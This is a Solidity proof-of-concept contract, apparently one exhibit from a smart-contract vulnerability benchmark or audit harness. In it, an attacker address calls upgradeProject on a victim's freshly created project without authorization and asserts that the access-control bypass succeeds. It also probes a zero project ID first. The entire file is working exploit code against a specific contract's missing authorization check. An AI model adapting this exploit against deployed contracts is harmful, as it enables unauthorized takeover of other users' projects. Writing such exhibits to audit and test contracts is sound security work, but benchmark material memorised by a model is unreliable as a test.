// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_270_L09_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xA77AC);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Probe zero projectId: hasProject should block this.
        vm.prank(attacker);
        (bool zeroOk,) = address(blueprint).call(
            abi.encodeWithSignature("upgradeProject(bytes32)", bytes32(0))
        );
        zeroOk; // expected false; not the exploit path

        // Create a real project as the victim.
        vm.prank(victim);
        bytes32 pid = blueprint.createProjectID();

        // Attacker resets the victim's project without authorization.
        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", pid);
        bool ok = _bypass("unauthorizedUpgradeProject", address(blueprint), data);
        assertTrue(ok, "upgradeProject bypass failed");
    }
}
